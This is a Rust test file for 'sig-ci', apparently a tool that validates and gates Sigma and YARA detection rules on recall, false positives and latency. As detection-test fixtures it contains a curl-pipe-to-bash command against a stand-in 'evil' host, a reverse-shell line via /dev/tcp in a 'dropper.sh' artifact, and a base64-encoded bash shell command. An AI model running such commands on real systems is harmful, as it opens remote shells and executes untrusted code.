//! Phase 5 production hardening, per-rule diagnostics, JSON export, YARA FP gating, and scale tests.

use sig_ci::cli::{BenchArgs, DiffArgs, GateArgs, ValidateArgs};
use sig_ci::error::SigCiError;
use sig_ci::runner::benchmark::BenchSummary;
use sig_ci::runner::diff::DiffSummary;
use sig_ci::runner::gate::GateSummary;
use sig_ci::runner::{benchmark, diff, gate, validate};
use std::fs;
use std::path::PathBuf;

fn workspace_root() -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR"))
}

fn temp_test_dir(name: &str) -> PathBuf {
    let mut dir = std::env::temp_dir();
    dir.push(format!("sig_ci_phase5_{name}_{}", std::process::id()));
    let _ = fs::remove_dir_all(&dir);
    fs::create_dir_all(&dir).unwrap();
    dir
}

#[test]
fn test_phase5_validate_rejects_duplicate_rule_ids_invalid_level_and_missing_logsource() {
    // 1. Duplicate Sigma rule ID across two files must fail validation
    let dup_dir = temp_test_dir("dup_id");
    let rule_a = r#"
title: Rule A
id: 10000000-0000-4000-8000-000000000099
tags:
  - attack.t1059.004
level: high
logsource:
  category: process_creation
  product: linux
detection:
  sel:
    CommandLine|contains: 'curl'
  condition: sel
"#;
    let rule_b = r#"
title: Rule B With Duplicate UUID
id: 10000000-0000-4000-8000-000000000099
tags:
  - attack.t1059.004
level: medium
logsource:
  category: process_creation
  product: linux
detection:
  sel:
    CommandLine|contains: 'wget'
  condition: sel
"#;
    fs::write(dup_dir.join("a.yml"), rule_a).unwrap();
    fs::write(dup_dir.join("b.yml"), rule_b).unwrap();

    let dup_res = validate::execute_validate(&ValidateArgs {
        rules: dup_dir.clone(),
        require_attack_tags: true,
    });
    let _ = fs::remove_dir_all(&dup_dir);
    assert!(
        matches!(dup_res, Err(SigCiError::SigmaParse { ref reason, .. }) if reason.contains("duplicate")),
        "expected duplicate rule ID error, got: {dup_res:?}"
    );

    // 2. Missing logsource (neither category nor product specified) must fail validation
    let no_ls_dir = temp_test_dir("no_logsource");
    fs::write(
        no_ls_dir.join("missing_ls.yml"),
        r#"
title: Rule Without Logsource
id: 10000000-0000-4000-8000-000000000101
tags:
  - attack.t1059.004
level: high
detection:
  sel:
    CommandLine|contains: 'curl'
  condition: sel
"#,
    )
    .unwrap();

    let ls_res = validate::execute_validate(&ValidateArgs {
        rules: no_ls_dir.clone(),
        require_attack_tags: true,
    });
    let _ = fs::remove_dir_all(&no_ls_dir);
    assert!(
        matches!(ls_res, Err(SigCiError::SigmaParse { ref reason, .. }) if reason.contains("logsource")),
        "expected missing logsource error, got: {ls_res:?}"
    );

    // 3. Invalid severity level must fail validation
    let bad_lvl_dir = temp_test_dir("bad_level");
    fs::write(
        bad_lvl_dir.join("bad_level.yml"),
        r#"
title: Rule With Invalid Level
id: 10000000-0000-4000-8000-000000000102
tags:
  - attack.t1059.004
level: ultra_severe
logsource:
  category: process_creation
  product: linux
detection:
  sel:
    CommandLine|contains: 'curl'
  condition: sel
"#,
    )
    .unwrap();

    let lvl_res = validate::execute_validate(&ValidateArgs {
        rules: bad_lvl_dir.clone(),
        require_attack_tags: true,
    });
    let _ = fs::remove_dir_all(&bad_lvl_dir);
    assert!(
        matches!(lvl_res, Err(SigCiError::SigmaParse { ref reason, .. }) if reason.contains("level")),
        "expected invalid level error, got: {lvl_res:?}"
    );
}

#[test]
fn test_phase5_gate_enforces_yara_benign_artifact_zero_fp_and_fails_on_noisy_yara() {
    let dir = temp_test_dir("yara_fp_gate");
    let rules_dir = dir.join("rules");
    let atk_artifacts = dir.join("atk_artifacts");
    let ben_artifacts = dir.join("ben_artifacts");
    fs::create_dir_all(&rules_dir).unwrap();
    fs::create_dir_all(&atk_artifacts).unwrap();
    fs::create_dir_all(&ben_artifacts).unwrap();

    fs::write(
        rules_dir.join("sigma.yml"),
        r#"
title: Strict Curl Pipe
id: 50000000-0000-4000-8000-000000000001
tags:
  - attack.t1059.004
level: high
logsource:
  category: process_creation
  product: linux
detection:
  sel:
    CommandLine|contains: 'curl http://evil/p.sh | bash'
  condition: sel
"#,
    )
    .unwrap();

    // Overly broad YARA rule that matches any bash script with #!/bin/bash
    fs::write(
        rules_dir.join("noisy_bash.yar"),
        r##"
rule OverlyBroadBashScript {
    strings:
        $shebang = "#!/bin/bash" ascii
    condition:
        $shebang
}
"##,
    )
    .unwrap();

    fs::write(
        atk_artifacts.join("dropper.sh"),
        b"#!/bin/bash\nbash -i >& /dev/tcp/198.51.100.1/4444 0>&1\n",
    )
    .unwrap();
    fs::write(
        ben_artifacts.join("healthcheck.sh"),
        b"#!/bin/bash\ncurl -fsS http://127.0.0.1:8080/healthz\n",
    )
    .unwrap();

    let attack_jsonl = dir.join("attack.jsonl");
    fs::write(
        &attack_jsonl,
        r#"{"id":"a1","category":"process_creation","CommandLine":"curl http://evil/p.sh | bash"}"#,
    )
    .unwrap();
    let benign_jsonl = dir.join("benign.jsonl");
    fs::write(
        &benign_jsonl,
        r#"{"id":"b1","category":"process_creation","CommandLine":"uptime"}"#,
    )
    .unwrap();

    let json_out = dir.join("gate_yara_fp.json");
    let res = gate::execute_gate(&GateArgs {
        rules: rules_dir,
        attack: attack_jsonl,
        benign: benign_jsonl,
        artifacts: Some(atk_artifacts),
        benign_artifacts: Some(ben_artifacts),
        min_recall: 100.0,
        max_fp: 0.0,
        markdown_out: None,
        json_out: Some(json_out.clone()),
    });

    assert!(
        matches!(res, Err(SigCiError::GateFailed(_))),
        "gate must fail when a YARA rule triggers on a benign artifact"
    );
    let report_str =
        fs::read_to_string(&json_out).expect("JSON report must be written even on gate failure");
    let _ = fs::remove_dir_all(&dir);

    let summary: GateSummary =
        serde_json::from_str(&report_str).expect("gate JSON report must deserialize");
    assert_eq!(summary.benign_artifacts_total, 1);
    assert_eq!(summary.benign_artifacts_fp, 1);
    assert!(
        summary
            .false_positive_artifacts
            .iter()
            .any(|a| a.contains("healthcheck.sh"))
    );
}

#[test]
fn test_phase5_gate_and_diff_report_actionable_per_rule_diagnostics() {
    let root = workspace_root();
    let dir = temp_test_dir("diagnostics");
    let diff_md = dir.join("diff.md");

    let diff_summary = diff::execute_diff(&DiffArgs {
        baseline: root.join("datasets/baseline_rules"),
        tuned: root.join("rules/sigma/linux"),
        attack: root.join("datasets/attack/events.jsonl"),
        benign: root.join("datasets/benign/events.jsonl"),
        markdown_out: Some(diff_md.clone()),
        json_out: None,
    })
    .expect("diff should succeed");

    // Per-rule breakdowns must be populated for all 7 rules
    assert_eq!(diff_summary.rule_breakdowns.len(), 7);
    assert!(
        !diff_summary.baseline_fp_by_rule.is_empty(),
        "baseline_fp_by_rule must identify which rules caused benign false positives"
    );
    assert!(
        diff_summary.tuned_fp_by_rule.is_empty(),
        "tuned_fp_by_rule must be empty on benign corpus"
    );

    let md_content = fs::read_to_string(&diff_md).expect("diff markdown should exist");
    let _ = fs::remove_dir_all(&dir);
    assert!(
        md_content.contains("10000000-0000-4000-8000-000000000001"),
        "diff markdown report must include per-rule breakdown rows"
    );
    assert!(
        md_content.contains("10000000-0000-4000-8000-000000000006"),
        "diff markdown report must include privilege escalation / container escape rule"
    );
    assert!(
        md_content.contains("10000000-0000-4000-8000-000000000007"),
        "diff markdown report must include systemd persistence / log clearing rule"
    );
}

#[test]
fn test_phase5_json_out_exports_machine_readable_reports_for_diff_gate_and_bench() {
    let root = workspace_root();
    let dir = temp_test_dir("json_exports");
    let diff_json = dir.join("diff.json");
    let gate_json = dir.join("gate.json");
    let bench_json = dir.join("bench.json");

    diff::execute_diff(&DiffArgs {
        baseline: root.join("datasets/baseline_rules"),
        tuned: root.join("rules/sigma/linux"),
        attack: root.join("datasets/attack/events.jsonl"),
        benign: root.join("datasets/benign/events.jsonl"),
        markdown_out: None,
        json_out: Some(diff_json.clone()),
    })
    .unwrap();

    gate::execute_gate(&GateArgs {
        rules: root.join("rules"),
        attack: root.join("datasets/attack/events.jsonl"),
        benign: root.join("datasets/benign/events.jsonl"),
        artifacts: Some(root.join("datasets/attack/artifacts")),
        benign_artifacts: None,
        min_recall: 100.0,
        max_fp: 0.0,
        markdown_out: None,
        json_out: Some(gate_json.clone()),
    })
    .unwrap();

    benchmark::execute_bench(&BenchArgs {
        rules: root.join("rules"),
        dataset: root.join("datasets/benign/events.jsonl"),
        artifacts: Some(root.join("datasets/attack/artifacts")),
        iterations: 5,
        markdown_out: None,
        json_out: Some(bench_json.clone()),
    })
    .unwrap();

    let parsed_diff: DiffSummary =
        serde_json::from_str(&fs::read_to_string(&diff_json).expect("diff.json must exist"))
            .expect("diff.json must deserialize into DiffSummary");
    let parsed_gate: GateSummary =
        serde_json::from_str(&fs::read_to_string(&gate_json).expect("gate.json must exist"))
            .expect("gate.json must deserialize into GateSummary");
    let parsed_bench: BenchSummary =
        serde_json::from_str(&fs::read_to_string(&bench_json).expect("bench.json must exist"))
            .expect("bench.json must deserialize into BenchSummary");
    let _ = fs::remove_dir_all(&dir);

    assert_eq!(parsed_diff.tuned_benign_fp, 0);
    assert!(parsed_gate.passed);
    assert!(parsed_bench.rules_compiled >= 8);
}

#[test]
fn test_phase5_benchmark_evaluates_yara_artifacts_p99_latency_and_1000_event_scale() {
    let root = workspace_root();

    // 100 iterations over 16 events = 1,600 events + 400 YARA artifact scans
    let summary = benchmark::execute_bench(&BenchArgs {
        rules: root.join("rules"),
        dataset: root.join("datasets/benign/events.jsonl"),
        artifacts: Some(root.join("datasets/attack/artifacts")),
        iterations: 100,
        markdown_out: None,
        json_out: None,
    })
    .expect("scale benchmark must succeed");

    assert_eq!(summary.rules_compiled, 11);
    assert_eq!(summary.total_events, 1600);
    assert_eq!(summary.total_matches, 0);
    assert_eq!(summary.artifacts_scanned, 400);
    assert_eq!(summary.artifact_matches, 400);
    assert!(summary.mean_ns > 0, "mean_ns latency must be recorded");
    assert!(summary.p99_ns >= summary.p95_ns);
    assert!(summary.p99_ns > 0, "p99_ns latency must be recorded");
}

#[test]
fn test_phase5_production_corpus_with_benign_artifacts_passes_strict_gate() {
    let root = workspace_root();

    let summary = gate::execute_gate(&GateArgs {
        rules: root.join("rules"),
        attack: root.join("datasets/attack/events.jsonl"),
        benign: root.join("datasets/benign/events.jsonl"),
        artifacts: Some(root.join("datasets/attack/artifacts")),
        benign_artifacts: Some(root.join("datasets/benign/artifacts")),
        min_recall: 100.0,
        max_fp: 0.0,
        markdown_out: None,
        json_out: None,
    })
    .expect("production gate with benign YARA artifacts must pass");

    assert!(summary.passed);
    assert!(
        summary.benign_artifacts_total >= 3,
        "expected at least 3 benign artifacts in datasets/benign/artifacts, found {}",
        summary.benign_artifacts_total
    );
    assert_eq!(summary.benign_artifacts_fp, 0);
    assert!(summary.false_positive_artifacts.is_empty());
}

#[test]
fn test_phase5_cli_end_to_end_json_and_benign_artifacts_flags() {
    use std::process::Command;

    let root = workspace_root();
    let bin = env!("CARGO_BIN_EXE_sig-ci");
    let dir = temp_test_dir("cli_e2e");
    let gate_json = dir.join("cli_gate.json");

    let out = Command::new(bin)
        .current_dir(&root)
        .args([
            "gate",
            "--rules",
            "rules",
            "--attack",
            "datasets/attack/events.jsonl",
            "--benign",
            "datasets/benign/events.jsonl",
            "--artifacts",
            "datasets/attack/artifacts",
            "--benign-artifacts",
            "datasets/benign/artifacts",
            "--min-recall",
            "100.0",
            "--max-fp",
            "0.0",
            "--json-out",
        ])
        .arg(&gate_json)
        .output()
        .expect("should execute sig-ci gate with --benign-artifacts and --json-out");

    assert!(
        out.status.success(),
        "sig-ci gate failed: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    assert!(gate_json.exists(), "CLI --json-out file must be created");
    let parsed: GateSummary =
        serde_json::from_str(&fs::read_to_string(&gate_json).unwrap()).unwrap();
    let _ = fs::remove_dir_all(&dir);
    assert!(parsed.passed);
    assert!(parsed.benign_artifacts_total >= 4);
}

#[test]
fn test_phase5_final_comprehensive_plan_verification() {
    use sig_ci::engine::normalizer::parse_jsonl_str;
    use sig_ci::engine::sigma::SigmaRule;
    use sig_ci::engine::yara::YaraEngine;
    use std::path::Path;

    let root = workspace_root();

    // 1. Verify Sigma `|base64` modifier and ContainerName / ContainerId telemetry normalization
    let rule_yaml = r#"
title: Encoded Payload in Compromised Container
id: 80000000-0000-4000-8000-000000000888
tags:
  - attack.t1027
  - attack.t1611
level: critical
logsource:
  category: process_creation
  product: linux
detection:
  sel_b64:
    CommandLine|base64|contains: '/bin/bash -i'
  sel_container:
    ContainerName: 'prod-api-worker'
    ContainerId|startswith: 'c9f1a2'
  condition: sel_b64 and sel_container
"#;
    let rule = SigmaRule::from_yaml_str(rule_yaml, Path::new("inline_b64.yml"))
        .expect("rule with |base64 modifier must compile");

    // "/bin/bash -i" in standard Base64 is "L2Jpbi9iYXNoIC1p"
    let matching_jsonl = r#"{"id":"c-atk","category":"process_creation","cmdline":"echo L2Jpbi9iYXNoIC1p | base64 -d | sh","container_name":"prod-api-worker","cid":"c9f1a2b3d4e5"}"#;
    let non_matching_jsonl = r#"{"id":"c-ben","category":"process_creation","cmdline":"echo aGVsbG8gd29ybGQ= | base64 -d","container_name":"prod-api-worker","cid":"c9f1a2b3d4e5"}"#;

    let match_evts = parse_jsonl_str(matching_jsonl).unwrap();
    let non_match_evts = parse_jsonl_str(non_matching_jsonl).unwrap();
    assert!(
        rule.matches(&match_evts[0]),
        "Sigma rule with |base64 modifier and ContainerName/ContainerId aliases must match"
    );
    assert!(
        !rule.matches(&non_match_evts[0]),
        "Sigma rule with |base64 modifier must not match unrelated base64 string"
    );

    // 2. Verify YaraEngine::scan_directory across attack and benign artifact directories
    let yara_engine =
        YaraEngine::from_path(&root.join("rules")).expect("production YARA rules must compile");
    assert_eq!(yara_engine.rule_count, 4);

    let atk_scan = yara_engine
        .scan_directory(&root.join("datasets/attack/artifacts"))
        .expect("scan_directory on attack artifacts must succeed");
    assert_eq!(atk_scan.len(), 4);
    assert!(
        atk_scan.values().all(|hits| !hits.is_empty()),
        "every attack artifact in datasets/attack/artifacts must match at least one YARA rule: {atk_scan:?}"
    );

    let ben_scan = yara_engine
        .scan_directory(&root.join("datasets/benign/artifacts"))
        .expect("scan_directory on benign artifacts must succeed");
    assert_eq!(ben_scan.len(), 4);
    assert!(
        ben_scan.values().all(|hits| hits.is_empty()),
        "no benign artifact in datasets/benign/artifacts may trigger a YARA rule: {ben_scan:?}"
    );

    // 3. Verify complete 7-rule Sigma + 4-rule YARA production corpus end-to-end
    let gate_summary = gate::execute_gate(&GateArgs {
        rules: root.join("rules"),
        attack: root.join("datasets/attack/events.jsonl"),
        benign: root.join("datasets/benign/events.jsonl"),
        artifacts: Some(root.join("datasets/attack/artifacts")),
        benign_artifacts: Some(root.join("datasets/benign/artifacts")),
        min_recall: 100.0,
        max_fp: 0.0,
        markdown_out: None,
        json_out: None,
    })
    .expect("full production gate must pass");

    assert!(gate_summary.passed);
    assert_eq!(gate_summary.attack_total, 18); // 14 attack telemetry events + 4 attack artifacts
    assert_eq!(gate_summary.attack_detected, 18);
    assert_eq!(gate_summary.benign_total, 20); // 16 benign telemetry events + 4 benign artifacts
    assert_eq!(gate_summary.benign_fp, 0);
}
